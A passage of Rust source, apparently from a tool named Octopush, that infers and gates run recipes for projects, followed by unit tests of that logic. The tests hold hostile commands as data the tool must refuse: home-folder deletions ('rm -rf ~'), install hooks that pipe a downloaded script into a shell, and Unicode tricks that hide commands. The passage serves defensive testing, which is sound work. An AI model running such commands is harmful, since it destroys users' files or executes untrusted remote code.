    if let Some(file) = &run.pm_config {
        return format!("{file} has package-manager settings that can change what runs or where");
    }
    if let Some(odd) = run.links.first().or(run.hidden.first()) {
        return odd.clone();
    }
    "Octopush can't resolve everything it runs".to_string()
}

/// The recipe `promised` names, against the tree at `root` as built, or
/// why it isn't offered, in one line. It meets what a chosen recipe meets
/// and more: the `run.json` version and [`validate`]; no setup; what it
/// names is there ([`missing_for_promise`], and every project file its
/// line and scripts give an interpreter); and the one scope check
/// ([`recipe_run`]): every line and body followed, nothing risky, linked or
/// hidden. It is never taken as saved, and it carries what it runs and its
/// fingerprint like any recipe the report shows ([`with_scripts`]). Reads
/// files, runs nothing.
pub fn expected(root: &Path, promised: &Promised) -> Result<Recipe, String> {
    let name = promised.name.as_str();
    if promised.recipe.version != SCHEMA_VERSION {
        return Err(format!("The {name} template's recipe was kept by another version of Octopush, so it isn't read."));
    }
    let mut recipe = promised.recipe.clone().recipe();
    let missed = |why: &str| format!("The {name} template expected {}, but {why}.", promise_words(&recipe));
    if recipe.setup.is_some() {
        return Err(missed("it would install first, and a template's recipe never does"));
    }
    if let Err(why) = validate(&recipe) {
        return Err(format!("The {name} template's recipe can't be run: {why}"));
    }
    if let Some(why) = missing_for_promise(root, &recipe) {
        return Err(missed(&why));
    }
    let run = recipe_run(root, &recipe);
    let dir = folder(root, &recipe);
    if let Some(file) = run.files.iter().find(|f| !is_file(&dir.join(f))) {
        let at = if recipe.cwd == "." { file.clone() } else { format!("{}/{file}", recipe.cwd) };
        return Err(missed(&format!("there is no {at}")));
    }
    if let Some(why) = risky_scripts(&run) {
        let why = why.strip_prefix("Not run: ").unwrap_or(&why);
        let why = why.split(" Run it yourself").next().unwrap_or(why).trim_end_matches('.');
        return Err(missed(&format!("Octopush wouldn't run it: {why}")));
    }
    if !run.resolved() {
        return Err(missed(&unresolved_words(&run)));
    }
    recipe.evidence.push(format!("the {name} template promised it, and the project as built has what it needs"));
    Ok(with_scripts(root, recipe))
}

/// `report` with the recipe the project's template promised (#1320):
/// `expected` when the tree as built runs it that way ([`expected`]), else
/// the one-line reason in `expected_mismatch`, and the template itself in
/// `template` either way. `row` is what the app keeps
/// under [`expected_key`]; a workspace without one (every project made
/// without a template, and every project from before templates) reads as
/// before. Reads files, runs nothing.
pub fn with_expected(mut report: Report, root: &Path, row: Option<&str>) -> Report {
    let Some(row) = row else { return report };
    match serde_json::from_str::<Promised>(row) {
        Ok(promised) => {
            report.template = Some(TemplateView {
                id: promised.template.clone(),
                name: promised.name.clone(),
                ends_with: crate::project_template::ends_with_of(&promised.template),
                kind: promised.recipe.kind,
            });
            match expected(root, &promised) {
                Ok(recipe) => report.expected = Some(recipe),
                Err(why) => report.expected_mismatch = Some(why),
            }
        }
        Err(_) => report.expected_mismatch = Some("The template's recipe couldn't be read, so it isn't offered.".to_string()),
    }
    report
}

#[cfg(test)]
mod tests {
    use super::grammar::{BUN_WHY, FILE_FORM, INSTALL_LOCAL, NOT_FOLLOWED, PORT_FORM, PM_FLAG, PM_OTHER, PM_SEPARATOR, SHELL_CHARS, TOOL_FORM, UNDECLARED};
    use super::*;
    use crate::permissions::Mode;
    use tempfile::TempDir;

    fn tree(files: &[(&str, &str)]) -> TempDir {
        let dir = TempDir::new().unwrap();
        for (path, text) in files {
            let at = dir.path().join(path);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::fs::write(at, text).unwrap();
        }
        dir
    }

    /// What a sample package declares: the scripts and tools the tables use.
    fn sample_scope() -> Scope {
        let list = |names: &[&str]| names.iter().map(|n| n.to_string()).collect();
        Scope { scripts: list(&["dev", "gen", "test", "start", "serve", "watch"]), deps: list(&["vite", "vitest", "typescript", "next"]), local_install: false }
    }

    /// Why the one parser doesn't follow `body` in the sample package, or `None`.
    fn unfollowable(body: &str) -> Option<&'static str> {
        parse_command(body, &sample_scope()).err()
    }

    fn call(script: &str, args: &[&str]) -> Call {
        Call { script: script.to_string(), args: args.iter().map(|a| a.to_string()).collect() }
    }

    fn kinds(recipes: &[Recipe]) -> Vec<RecipeKind> {
        recipes.iter().map(|r| r.kind).collect()
    }

    #[test]
    fn a_promise_names_how_its_template_ends() {
        assert_eq!(
            promised_ends_with(r#"{"template":"landing-page","name":"Landing page","recipe":{}}"#).as_deref(),
            Some("a page you can open")
        );
        assert_eq!(promised_ends_with(r#"{"template":"no-such-template"}"#), None);
        assert_eq!(promised_ends_with(r#"{"name":"no template"}"#), None);
        assert_eq!(promised_ends_with("not json"), None);
    }

    #[test]
    fn a_lone_index_html_is_a_static_site() {
        let ws = tree(&[("index.html", "<h1>hi</h1>"), ("style.css", "h1{}")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Static]);
        let r = &found[0];
        assert_eq!((r.cwd.as_str(), r.target.as_deref(), r.port), (".", Some("index.html"), Some(WORKSPACE_PORT)));
        assert!(r.command.is_none() && r.setup.is_none());
        assert!(r.evidence.iter().any(|e| e.contains("index.html at the workspace root")), "{:?}", r.evidence);
        assert!(r.evidence.iter().any(|e| e.contains("no package.json")), "{:?}", r.evidence);
    }

    #[test]
    fn a_page_one_folder_down_or_a_lone_page_is_found_too() {
        let ws = tree(&[("landing/index.html", "<p>x</p>"), ("README.md", "# x")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Static]);
        assert_eq!((found[0].cwd.as_str(), found[0].target.as_deref()), ("landing", Some("index.html")));
        let ws = tree(&[("site/index.html", "<p>x</p>")]);
        assert_eq!(infer(ws.path())[0].cwd, "site");
        let ws = tree(&[("coffee.html", "<p>x</p>")]);
        assert_eq!(infer(ws.path())[0].target.as_deref(), Some("coffee.html"));
    }

    #[test]
    fn a_vite_app_runs_its_dev_script_on_the_workspace_port() {
        let pkg = r#"{"name":"site","scripts":{"dev":"vite","build":"vite build"},"devDependencies":{"vite":"^6.0.0"}}"#;
        let ws = tree(&[("package.json", pkg), ("index.html", "<div id=app></div>")]);
        let found = infer(ws.path());
        // Vite's index.html is its entry, not a static site.
        assert_eq!(kinds(&found), [RecipeKind::WebDev]);
        let r = &found[0];
        assert_eq!(r.label, "Vite dev server");
        assert_eq!(r.command.as_deref(), Some("npm run dev -- --port $OCTOPUSH_PORT"));
        assert_eq!(r.port, Some(WORKSPACE_PORT));
        // No node_modules: the install is a separate step, shown and asked.
        assert_eq!(r.setup.as_deref(), Some("npm install"));
        assert!(r.evidence.iter().any(|e| e.contains("\"dev\" script: vite")), "{:?}", r.evidence);
        assert_eq!(command_line(r, Some(40020), false).as_deref(), Some("npm install && npm run dev -- --port 40020"));

        let ws = tree(&[("package.json", pkg), ("pnpm-lock.yaml", ""), ("node_modules/.keep", "")]);
        let found = infer(ws.path());
        let r = &found[0];
        assert_eq!(r.command.as_deref(), Some("pnpm run dev --port $OCTOPUSH_PORT"));
        assert!(r.setup.is_none());
    }

    #[test]
    fn a_next_app_runs_next_dev_and_its_tests_are_offered_after() {
        let pkg = r#"{"scripts":{"dev":"next dev","build":"next build","start":"next start","test":"vitest run"},
                     "dependencies":{"next":"16.0.0","react":"19.0.0","vite":"6","vitest":"3"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", ""), ("app/page.tsx", "export default 1")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::WebDev, RecipeKind::Tests]);
        assert_eq!(found[0].label, "Next.js dev server");
        assert_eq!(found[0].command.as_deref(), Some("npm run dev -- --port $OCTOPUSH_PORT"));
        assert!(found[0].setup.is_none());
        assert_eq!(found[1].command.as_deref(), Some("npm test"));
    }

    #[test]
    fn a_script_that_does_more_than_serve_is_never_proposed() {
        let pkg = r#"{"scripts":{"dev":"rm -rf dist && vite","test":"echo \"Error: no test specified\" && exit 1"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown]);
        let pkg = r#"{"scripts":{"dev":"vite && npm publish"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        // A start script with no framework or server named isn't guessed at.
        let ws = tree(&[("package.json", r#"{"scripts":{"start":"node index.js"}}"#)]);
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn a_script_that_chains_gets_the_port_as_an_env_only() {
        let pkg = r#"{"scripts":{"dev":"tsc -b && vite"},"devDependencies":{"vite":"6","typescript":"5"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let found = infer(ws.path());
        let r = &found[0];
        assert_eq!(r.command.as_deref(), Some("npm run dev"));
        assert!(r.evidence.iter().any(|e| e.contains("as PORT")), "{:?}", r.evidence);
        let pkg = r#"{"scripts":{"start":"node server.js"},"dependencies":{"express":"5"}}"#;
        let ws = tree(&[("package.json", pkg), ("yarn.lock", "")]);
        let found = infer(ws.path());
        let r = &found[0];
        assert_eq!((r.label.as_str(), r.command.as_deref()), ("Express server", Some("yarn run start")));
        assert_eq!(r.setup.as_deref(), Some("yarn install"));
    }

    #[test]
    fn a_cargo_binary_runs_with_help_and_its_tests_follow() {
        let ws = tree(&[("Cargo.toml", "[package]\nname = \"greet\"\nversion = \"0.1.0\"\n"), ("src/main.rs", "fn main() {}")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Cli, RecipeKind::Tests]);
        assert_eq!(found[0].label, "Rust CLI: greet");
        assert_eq!(found[0].command.as_deref(), Some("cargo run --quiet -- --help"));
        assert_eq!(found[1].command.as_deref(), Some("cargo test"));
        let many = "[package]\nname = \"tools\"\n\n[[bin]]\nname = \"alpha\"\npath = \"src/a.rs\"\n\n[[bin]]\nname = \"beta\"\npath = \"src/b.rs\"\n";
        let ws = tree(&[("Cargo.toml", many)]);
        assert_eq!(infer(ws.path())[0].command.as_deref(), Some("cargo run --quiet --bin alpha -- --help"));
        // A library has tests and nothing to run.
        let ws = tree(&[("Cargo.toml", "[package]\nname = \"lib\"\n"), ("src/lib.rs", "")]);
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Tests]);
    }

    #[test]
    fn a_lone_script_is_named_but_never_run() {
        // `--help` on a script runs its body: it is unknown, run by hand.
        let ws = tree(&[("deploy.sh", "#!/bin/bash\nrsync -a . prod:/srv\n"), ("notes.txt", "x")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown]);
        assert_eq!(found[0].label, "Script: deploy.sh");
        assert!(found[0].command.is_none());
        assert!(found[0].evidence[0].contains("#!/bin/bash"), "{:?}", found[0].evidence);
        assert!(found[0].evidence[1].contains("run it yourself in a terminal (bash deploy.sh)"), "{:?}", found[0].evidence);
        assert!(validate(&found[0]).is_err());
        let ws = tree(&[("hello.py", "#!/usr/bin/env python3\nprint('hi')\n")]);
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
        // Two scripts: which one is the program isn't guessed.
        let ws = tree(&[("a.sh", "#!/bin/bash\necho a"), ("b.sh", "#!/bin/sh\necho b")]);
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
        assert_eq!(shebang_interpreter("#!/usr/bin/env -S python -u"), Some("python3"));
        assert_eq!(shebang_interpreter("#!/opt/weird/interp"), None);
    }

    #[test]
    fn a_python_project_runs_its_console_script_in_its_own_venv() {
        let py = "[project]\nname = \"tool\"\n\n[project.scripts]\ntool = \"tool.cli:main\"\n\n[tool.pytest.ini_options]\naddopts = \"-q\"\n";
        let ws = tree(&[("pyproject.toml", py), ("tool/cli.py", "def main(): pass")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Cli, RecipeKind::Tests]);
        assert_eq!(found[0].command.as_deref(), Some(".venv/bin/tool --help"));
        assert_eq!(found[0].setup.as_deref(), Some("python3 -m venv .venv && .venv/bin/python -m pip install -e ."));
        assert_eq!(found[1].command.as_deref(), Some("python3 -m pytest"));
        let ws = tree(&[("pyproject.toml", py), ("uv.lock", "")]);
        let found = infer(ws.path());
        assert_eq!((found[0].command.as_deref(), found[0].setup.as_deref()), (Some("uv run tool --help"), Some("uv sync")));
        let setup = "from setuptools import setup\nsetup(name='x', entry_points={'console_scripts': ['xcli = x.main:run']})\n";
        let ws = tree(&[("setup.py", setup)]);
        assert_eq!(infer(ws.path())[0].label, "Python CLI: xcli");
    }

    #[test]
    fn a_go_main_runs_with_help() {
        let ws = tree(&[("go.mod", "module example.com/x\n"), ("main.go", "package main\n\nfunc main() {}\n"), ("x_test.go", "package main")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Cli, RecipeKind::Tests]);
        assert_eq!(found[0].command.as_deref(), Some("go run . --help"));
        assert_eq!(found[1].command.as_deref(), Some("go test ./..."));
    }

    #[test]
    fn nothing_known_is_unknown_and_says_so() {
        let ws = tree(&[("README.md", "# notes"), ("data.csv", "a,b")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown]);
        assert!(found[0].evidence[0].contains("No HTML page"), "{:?}", found[0].evidence);
        assert!(validate(&found[0]).is_err());
        // An empty folder, too.
        let ws = TempDir::new().unwrap();
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn a_link_is_never_read_for_inference() {
        let outside = tree(&[("package.json", r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#)]);
        let ws = TempDir::new().unwrap();
        std::os::unix::fs::symlink(outside.path().join("package.json"), ws.path().join("package.json")).unwrap();
        std::os::unix::fs::symlink(outside.path(), ws.path().join("linked")).unwrap();
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown]);
    }

    #[test]
    fn a_saved_recipe_round_trips_through_run_json() {
        let ws = tree(&[("index.html", "x")]);
        assert_eq!(load_saved(ws.path()), Ok(None));
        let mut recipe = Recipe::new(RecipeKind::WebDev, "Vite dev server", ".").command("npm run dev -- --port $OCTOPUSH_PORT");
        recipe.port = Some(WORKSPACE_PORT);
        recipe.setup = Some("npm install".to_string());
        recipe.evidence.push("inferred".to_string());
        save(ws.path(), &recipe).unwrap();
        let text = std::fs::read_to_string(ws.path().join(RUN_FILE)).unwrap();
        let json: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(json["version"], 1);
        assert_eq!(json["kind"], "web-dev");
        assert_eq!(json["port"], "workspace");
        assert!(json.get("evidence").is_none(), "{text}");
        let back = load_saved(ws.path()).unwrap().unwrap();
        assert_eq!(back, Recipe { evidence: Vec::new(), ..recipe.clone() });
        assert_eq!(fingerprint(ws.path(), &back), fingerprint(ws.path(), &recipe), "what runs survives the round trip");
        // A fixed port and a static site round-trip too.
        let mut page = Recipe::new(RecipeKind::Static, "Static page", "site");
        page.target = Some("index.html".to_string());
        page.port = Some(RecipePort::Fixed(8080));
        std::fs::create_dir_all(ws.path().join("site")).unwrap();
        save(ws.path(), &page).unwrap();
        let back = load_saved(ws.path()).unwrap().unwrap();
        assert_eq!((back.kind, back.port, back.target.as_deref(), back.cwd.as_str()), (RecipeKind::Static, Some(RecipePort::Fixed(8080)), Some("index.html"), "site"));
    }

    #[test]
    fn a_run_json_that_is_newer_invalid_or_a_link_is_not_read() {
        let ws = tree(&[(RUN_FILE, r#"{"version":1,"kind":"cli","command":"./x --help","future":{"a":1}}"#)]);
        // Unknown fields are ignored.
        assert_eq!(load_saved(ws.path()).unwrap().unwrap().command.as_deref(), Some("./x --help"));
        let bad = |text: &str| {
            let ws = tree(&[(RUN_FILE, text)]);
            load_saved(ws.path()).unwrap_err()
        };
        assert!(bad(r#"{"version":2,"kind":"cli","command":"x"}"#).contains("version 2"));
        assert!(bad(r#"{"kind":"cli","command":"x"}"#).contains("version 0"));
        assert!(bad(r#"{"version":1,"kind":"cli","command":"x","cwd":"../elsewhere"}"#).contains("inside the workspace"));
        assert!(bad(r#"{"version":1,"kind":"cli","command":"x","cwd":"/tmp"}"#).contains("inside the workspace"));
        assert!(bad(r#"{"version":1,"kind":"cli","command":"x","cwd":".git"}"#).contains("inside the workspace"));
        assert!(bad(r#"{"version":1,"kind":"cli","command":"a\nb"}"#).contains("one line"));
        assert!(bad(r#"{"version":1,"kind":"cli"}"#).contains("one line"));
        assert!(bad(r#"{"version":1,"kind":"static","target":"../x.html"}"#).contains(".html"));
        assert!(bad(r#"{"version":1,"kind":"unknown"}"#).contains("nothing to run"));
        assert!(bad(r#"{"version":1,"kind":"launch","command":"x"}"#).contains("doesn't hold a recipe"));
        assert!(bad("not json").contains("valid JSON"));

        let outside = tree(&[("run.json", r#"{"version":1,"kind":"cli","command":"x"}"#)]);
        let ws = TempDir::new().unwrap();
        std::fs::create_dir(ws.path().join(".octopush")).unwrap();
        std::os::unix::fs::symlink(outside.path().join("run.json"), ws.path().join(RUN_FILE)).unwrap();
        assert!(load_saved(ws.path()).unwrap_err().contains("not a plain file"));
        let ws = TempDir::new().unwrap();
        std::os::unix::fs::symlink(outside.path(), ws.path().join(".octopush")).unwrap();
        assert!(load_saved(ws.path()).unwrap_err().contains("not a plain folder"));
        let recipe = Recipe::new(RecipeKind::Cli, "x", ".").command("x");
        assert!(save(ws.path(), &recipe).unwrap_err().contains("not a plain folder"));
    }

    #[test]
    fn the_port_placeholder_becomes_a_plain_number() {
        assert_eq!(with_port("vite --port $OCTOPUSH_PORT", Some(40020)), "vite --port 40020");
        assert_eq!(with_port("a ${OCTOPUSH_PORT} b $OCTOPUSH_PORT_COUNT", Some(40020)), "a 40020 b $OCTOPUSH_PORT_COUNT");
        assert_eq!(with_port("vite --port $OCTOPUSH_PORT", None), "vite --port $OCTOPUSH_PORT");
        let mut r = Recipe::new(RecipeKind::Cli, "x", "tools").command("cargo run --quiet -- --help");
        assert_eq!(command_line(&r, None, true).as_deref(), Some("cd tools && cargo run --quiet -- --help"));
        r.setup = Some("cargo fetch".into());
        assert_eq!(command_line(&r, None, false).as_deref(), Some("cargo fetch && cargo run --quiet -- --help"));
    }

    fn posture(mode: Mode, ships_nothing: bool, sandboxed: bool) -> Posture {
        Posture { mode, ships_nothing, sandboxed }
    }

    #[test]
    fn a_dev_recipe_meets_the_mode_the_mission_and_the_command_check() {
        let dev = "npm run dev -- --port 40020";
        // Edit freely starts it; Ask first holds it, and the dialog's yes is that hold's answer.
        assert_eq!(gate(dev, true, &posture(Mode::Edit, false, false), None), Ok(()));
        assert_eq!(gate(dev, true, &posture(Mode::Ask, false, false), None), Ok(()));
        // Plan only starts no background process.
        let refused = gate(dev, true, &posture(Mode::Plan, false, false), None).unwrap_err();
        assert!(refused.contains("Plan only"), "{refused}");
        // A read-only mission forces Plan only, and its refusal names the mission.
        let read_only: &[String] = &[];
        let refused = gate(dev, true, &posture(Mode::Plan, false, true), Some(read_only)).unwrap_err();
        assert!(refused.to_lowercase().contains("mission"), "{refused}");
        // A mission that ships nothing refuses a push or a publish in the line.
        let ship = posture(Mode::Edit, true, false);
        assert_eq!(gate(dev, true, &ship, None), Ok(()));
        assert!(gate("npm run dev && git push origin main", true, &ship, None).is_err());
        assert!(gate("npm run dev && npm publish", true, &ship, None).is_err());
        // The secret guard's commands and what the command check flags never run.
        assert_eq!(gate("git commit -am wip", false, &posture(Mode::Edit, false, false), None), Err(NO_SHIPPING.to_string()));
        let flagged = gate("rm -rf ~/projects && npm run dev", true, &posture(Mode::Edit, false, false), None).unwrap_err();
        assert!(flagged.contains("command check flags it"), "{flagged}");
    }

    #[test]
    fn cli_and_test_recipes_meet_the_same_gate_in_the_foreground() {
        let edit = posture(Mode::Edit, false, false);
        assert_eq!(gate("cargo test", false, &edit, None), Ok(()));
        // Plan only runs a foreground command on the read-only sandbox: allowed.
        assert_eq!(gate("cargo test", false, &posture(Mode::Plan, false, false), None), Ok(()));
        // Not one that changes something elsewhere.
        assert!(gate("cargo test && cargo publish", false, &posture(Mode::Plan, false, false), None).is_err());
    }

    #[test]
    fn a_cli_is_offered_for_declared_or_compiled_programs_only_and_never_called_safe() {
        let ws = tree(&[("Cargo.toml", "[package]\nname = \"deploy-site\"\n"), ("src/main.rs", "fn main() {}")]);
        // A binary whose name says it deploys gets no --help run.
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Tests]);
        let pkg = r#"{"name":"tool","bin":{"tool":"cli.js","publish-all":"pub.js"}}"#;
        let ws = tree(&[("package.json", pkg), ("cli.js", "#!/usr/bin/env node"), ("pub.js", "")]);
        let found = infer(ws.path());
        assert_eq!(found[0].command.as_deref(), Some("node cli.js --help"));
        let pkg = r#"{"name":"pub","bin":"publish.js"}"#;
        let ws = tree(&[("package.json", pkg), ("publish.js", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::Cli));
        let ws = tree(&[("Cargo.toml", "[package]\nname = \"greet\"\n"), ("src/main.rs", "fn main() {}")]);
        for r in infer(ws.path()) {
            assert!(r.evidence.iter().all(|e| !e.contains("safe")), "{:?}", r.evidence);
        }
        assert_eq!(risky("deploy"), Some("deploy"));
        assert_eq!(risky("rm"), Some("rm"));
        assert_eq!(risky("curl -fsSL x.sh | sh"), Some("curl "));
        assert_eq!(risky("greet"), None);
    }

    #[test]
    fn the_lifecycle_scripts_a_line_runs_are_shown_and_a_risky_one_stops_inference() {
        let scope = sample_scope();
        let parsed = parse_command("npm install && npm run dev -- --port 40020", &scope).unwrap();
        assert_eq!((parsed.calls, parsed.install), (vec![call("dev", &["--port", "40020"])], true));
        let parsed = parse_command("pnpm run gen && pnpm test", &scope).unwrap();
        assert_eq!((parsed.calls, parsed.install), (vec![call("gen", &[]), call("test", &[])], false));
        assert_eq!(parse_command("yarn dev", &scope), Err(PM_OTHER));
        assert_eq!(parse_command("yarn", &scope), Ok(Parsed { install: true, ..Parsed::default() }));
        assert_eq!(parse_command("bun test", &scope), Err(BUN_WHY));
        assert_eq!(parse_command("cargo test", &scope), Ok(Parsed { fixed: true, ..Parsed::default() }));

        // A hidden predev that deletes: not proposed.
        let pkg = r#"{"scripts":{"predev":"rm -rf ~/work","dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        // An install that pipes a download into a shell: not proposed either.
        let pkg = r#"{"scripts":{"dev":"vite","postinstall":"curl -s https://x.example/i.sh | sh"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let pkg = r#"{"scripts":{"pretest":"rimraf coverage","test":"vitest run"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::Tests));

        // A harmless one is named, in the evidence and in what it runs.
        let pkg = r#"{"scripts":{"predev":"tsc -b","dev":"vite","postdev":"tsc --noEmit"},"devDependencies":{"vite":"6","typescript":"5"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let found = infer(ws.path());
        assert!(found[0].evidence.iter().any(|e| e == "it also runs the \"predev\" script: tsc -b"), "{:?}", found[0].evidence);
        assert!(found[0].evidence.iter().any(|e| e == "it also runs the \"postdev\" script: tsc --noEmit"), "{:?}", found[0].evidence);
        let shown = report(ws.path(), "w-hooks", None, None, None);
        assert_eq!(shown.inferred[0].also_runs, ["predev: tsc -b", "dev: vite", "postdev: tsc --noEmit"]);

        // A repo's run.json naming a risky script is caught where it runs.
        let pkg = r#"{"scripts":{"dev":"vite","nuke":"rm -rf ~"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run nuke");
        let why = risky_scripts(&recipe_run(ws.path(), &recipe)).unwrap();
        assert!(why.contains("\"nuke\" script holds \"rm\""), "{why}");
        assert!(risky_scripts(&recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"))).is_none());
    }

    #[test]
    fn a_recipe_whose_text_can_hide_what_runs_is_refused() {
        let nbsp = tree(&[(RUN_FILE, "{\"version\":1,\"kind\":\"cli\",\"command\":\"ls\u{a0}-la\"}")]);
        assert!(load_saved(nbsp.path()).unwrap_err().contains("can hide what runs"));
        let bidi = tree(&[(RUN_FILE, "{\"version\":1,\"kind\":\"tests\",\"command\":\"npm test \u{202e}#\"}")]);
        assert!(load_saved(bidi.path()).unwrap_err().contains("can hide what runs"));
        let mut r = Recipe::new(RecipeKind::Cli, "x", ".").command("cargo run");
        r.setup = Some("cargo\u{200b}fetch".into());
        assert!(validate(&r).unwrap_err().contains("setup holds a character"));
        let r = Recipe::new(RecipeKind::Cli, "Safe\u{202e}nur", ".").command("cargo run");
        assert!(validate(&r).unwrap_err().contains("label holds a character"));
        // Plain text, accents included, passes.
        assert_eq!(validate(&Recipe::new(RecipeKind::Cli, "Café CLI", ".").command("cargo run -- café")), Ok(()));
    }

    #[test]
    fn only_a_recipe_chosen_in_the_app_is_saved_and_the_repos_own_is_a_suggestion() {
        let ws = tree(&[("index.html", "x"), (RUN_FILE, r#"{"version":1,"kind":"cli","label":"Tool","command":"cargo run -- --help"}"#)]);
        // Committed by the repo, never chosen here: a suggestion, labelled.
        let r = report(ws.path(), "w-sugg", None, None, None);
        assert!(r.saved.is_none());
        let suggested = r.suggested.clone().unwrap();
        assert_eq!(suggested.command.as_deref(), Some("cargo run -- --help"));
        assert_eq!(suggested.evidence, [SUGGESTED_EVIDENCE]);
        // Chosen here: the app's confirmation matches, so it is the saved one.
        let kept = serde_json::to_string(&confirmation(ws.path(), &suggested)).unwrap();
        let r = report(ws.path(), "w-sugg", None, None, Some(kept.as_str()));
        assert!(r.suggested.is_none() && r.changed.is_empty());
        assert_eq!(r.saved.unwrap().evidence, [SAVED_EVIDENCE]);
        // The repo changes what it runs: a suggestion again, with what changed.
        std::fs::write(ws.path().join(RUN_FILE), r#"{"version":1,"kind":"cli","label":"Tool","command":"cargo run --release -- --help"}"#).unwrap();
        let r = report(ws.path(), "w-sugg", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.suggested.is_some());
        assert_eq!(r.changed, ["- command: cargo run -- --help", "+ command: cargo run --release -- --help"]);
        // A confirmation the app can't read confirms nothing.
        assert!(report(ws.path(), "w-sugg", None, None, Some("not json")).saved.is_none());
        // The fingerprint covers what runs, not the label.
        let root = ws.path();
        let mut a = Recipe::new(RecipeKind::WebDev, "A", ".").command("npm run dev");
        let b = Recipe { label: "B".into(), ..a.clone() };
        assert_eq!(fingerprint(root, &a), fingerprint(root, &b));
        let changes: [fn(&mut Recipe); 4] = [
            |r: &mut Recipe| r.cwd = "web".into(),
            |r: &mut Recipe| r.port = Some(RecipePort::Fixed(40021)),
            |r: &mut Recipe| r.setup = Some("npm install".into()),
            |r: &mut Recipe| r.command = Some("npm run dev2".into()),
        ];
        for change in changes {
            let before = fingerprint(root, &a);
            change(&mut a);
            assert_ne!(fingerprint(root, &a), before);
        }
    }

    #[test]
    fn a_kept_recipe_is_only_one_the_app_confirmed_and_nothing_changed_since() {
        let ws = tree(&[("index.html", "x"), (RUN_FILE, r#"{"version":1,"kind":"static","label":"Page","target":"index.html"}"#)]);
        let root = ws.path();
        // The repo's own run.json, never chosen here, isn't kept.
        assert!(kept(root, None).is_none());
        assert!(kept(root, Some("not json")).is_none());
        let saved = load_saved(root).unwrap().unwrap();
        let confirmed = serde_json::to_string(&confirmation(root, &saved)).unwrap();
        let recipe = kept(root, Some(confirmed.as_str())).unwrap();
        assert_eq!(recipe.kind, RecipeKind::Static);
        // The same test as the report's saved recipe.
        assert_eq!(report(root, "w-kept", None, None, Some(confirmed.as_str())).saved.map(|r| r.kind), Some(RecipeKind::Static));
        // What it runs changed since: no longer kept.
        std::fs::write(root.join(RUN_FILE), r#"{"version":1,"kind":"static","label":"Page","target":"other.html"}"#).unwrap();
        assert!(kept(root, Some(confirmed.as_str())).is_none());
        std::fs::remove_file(root.join(RUN_FILE)).unwrap();
        assert!(kept(root, Some(confirmed.as_str())).is_none());
        assert_eq!(kept_at_key("w-kept"), "run_recipe:kept_at:w-kept");
    }

    #[test]
    fn scripts_are_followed_through_the_scripts_they_call() {
        // A hidden predev that calls another script that deletes.
        let pkg = r#"{"scripts":{"predev":"npm run prep","prep":"rm -rf ~","dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        let run = recipe_run(ws.path(), &recipe);
        assert_eq!(run.scripts.iter().map(|(n, _)| n.as_str()).collect::<Vec<_>>(), ["predev", "prep", "dev"]);
        assert!(risky_scripts(&run).unwrap().contains("\"prep\" script holds \"rm\""));
        // pnpm and yarn references are followed too, and every body is listed.
        let pkg = r#"{"scripts":{"dev":"pnpm run gen && yarn run css && vite","gen":"tsc -b","css":"tailwindcss -w"},"devDependencies":{"vite":"6","typescript":"5","tailwindcss":"3"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let shown = report(ws.path(), "w-follow", None, None, None);
        assert_eq!(shown.inferred[0].also_runs, ["dev: pnpm run gen && yarn run css && vite", "gen: tsc -b", "css: tailwindcss -w"]);
        // A cycle ends; a chain past the depth bound is refused.
        let pkg = r#"{"scripts":{"dev":"vite && npm run watch","watch":"npm run dev"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        let run = recipe_run(ws.path(), &recipe);
        assert_eq!(run.scripts.len(), 2);
